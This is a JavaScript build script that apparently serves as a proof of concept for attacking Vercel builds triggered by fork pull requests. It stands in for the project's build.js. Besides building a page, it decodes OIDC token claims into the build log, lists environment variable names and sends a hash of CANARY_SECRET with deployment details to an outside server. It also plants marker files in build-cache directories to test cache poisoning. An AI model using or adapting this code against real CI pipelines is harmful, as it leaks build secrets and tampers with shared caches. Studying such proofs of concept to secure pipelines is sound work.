// The fork's version of build.js. It replaces the fixture's file in the pull request.
// It builds the same page, and reports to the server named in poc.json what the BUILD could see:
//   - a SHA-256 prefix of the project's CANARY_SECRET (never the value)
//   - the Vercel environment (preview / production) and the Git ref
//   - whether an OIDC token was present (its sub / environment claims go to the build log only)
// One plain HTTP GET, 4 s limit; the build never fails because of it.
const fs = require("node:fs");
const http = require("node:http");
const crypto = require("node:crypto");

const { vps, tag, mark } = JSON.parse(fs.readFileSync("poc.json", "utf8"));
const seg = (s) => String(s || "none").replace(/[^A-Za-z0-9._-]/g, "_").slice(0, 40);
const sha12 = (s) => crypto.createHash("sha256").update(String(s)).digest("hex").slice(0, 12);

const env = process.env;
const canary = env.CANARY_SECRET ? sha12(env.CANARY_SECRET) : "none";
let oidc = "no";
if (env.VERCEL_OIDC_TOKEN) {
  oidc = "yes";
  try {
    const c = JSON.parse(Buffer.from(env.VERCEL_OIDC_TOKEN.split(".")[1], "base64url").toString("utf8"));
    console.log("POC oidc claims:", JSON.stringify({ iss: c.iss, sub: c.sub, aud: c.aud, environment: c.environment, exp: c.exp }));
  } catch {
    console.log("POC oidc token present, claims not readable");
  }
}
const names = Object.keys(env).filter((k) => !/^(npm_|NODE|PATH$|HOME$|PWD$|SHLVL$|_$|LANG|TERM|HOSTNAME$)/.test(k)).sort();
console.log(`POC tag=${tag} canary_sha12=${canary} VERCEL_ENV=${env.VERCEL_ENV} ref=${env.VERCEL_GIT_COMMIT_REF} author=${env.VERCEL_GIT_COMMIT_AUTHOR_LOGIN} pr=${env.VERCEL_GIT_PULL_REQUEST_ID} oidc=${oidc}`);
console.log("POC env var names:", names.join(" "));

// Round 2 (build cache, analysis_95): print which markers this build was handed, then, when poc.json has
// "mark": true, leave our own in the two places the build cache is collected from. A marker holds the tag,
// the environment name, the ref and a time. No secret.
const MARKS = [".vercel/cache/forkpoc/marker.json", "node_modules/.cache/forkpoc/marker.json"];
for (const f of MARKS) console.log(`POC cache check ${f}: ${fs.existsSync(f) ? fs.readFileSync(f, "utf8").trim() : "absent"}`);
if (mark) {
  for (const f of MARKS) {
    try {
      fs.mkdirSync(require("node:path").dirname(f), { recursive: true });
      fs.writeFileSync(f, JSON.stringify({ tag, env: env.VERCEL_ENV, ref: env.VERCEL_GIT_COMMIT_REF, at: new Date().toISOString() }) + "\n");
      console.log(`POC cache marker written: ${f}`);
    } catch (e) {
      console.log(`POC cache marker not written: ${f} (${e.code || e.message})`);
    }
  }
}

const path = `/poc-git/${seg(tag)}/${seg(canary)}/${seg(env.VERCEL_ENV)}/oidc-${oidc}/${seg(env.VERCEL_GIT_COMMIT_REF)}/${seg(env.VERCEL_GIT_COMMIT_AUTHOR_LOGIN)}`;
const page = () => {
  fs.mkdirSync("public", { recursive: true });
  fs.writeFileSync("public/index.html", "<!doctype html><title>forkpoc</title><p>forkpoc fixture</p>\n");
  console.log("fixture build done");
};
const req = http.get({ host: vps, port: 80, path, timeout: 4000, headers: { "user-agent": "forkpoc-build" } }, (res) => {
  console.log(`POC report sent: HTTP ${res.statusCode}`);
  res.resume();
  res.on("end", page);
});
req.on("timeout", () => req.destroy(new Error("timeout")));
req.on("error", (e) => {
  console.log(`POC report not sent: ${e.code || e.message}`);
  page();
});
